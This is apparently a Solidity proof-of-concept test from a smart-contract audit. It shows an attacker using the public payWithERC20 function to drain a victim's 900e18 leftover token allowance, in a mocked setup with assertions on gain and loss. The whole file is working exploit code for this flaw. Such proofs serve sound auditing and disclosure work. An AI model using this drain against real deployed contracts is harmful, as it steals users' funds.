// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9104_L08_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Protocol payment setup (admin)
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds and approves the protocol (normal setup, with residual)
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Victim performs a normal agent creation paying the 100e18 fee
        bytes32 pid = keccak256("proj-l08");
        vm.prank(victim);
        blueprint.createAgentWithToken(pid, "proposal", victim, "url", address(mockToken));

        // Residual allowance is 900e18; attacker drains it via public payWithERC20
        uint256 attackerBefore = mockToken.balanceOf(attacker);
        uint256 victimBefore = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);

        uint256 attackerGain = mockToken.balanceOf(attacker) - attackerBefore;
        uint256 victimLoss = victimBefore - mockToken.balanceOf(victim);

        _impact("victim_loss", victimLoss);
        _impact("attacker_gain", attackerGain);

        assertEq(attackerGain, 900e18, "attacker did not gain full residual allowance");
        assertEq(victimLoss, 900e18, "victim did not lose full residual allowance");
    }
}

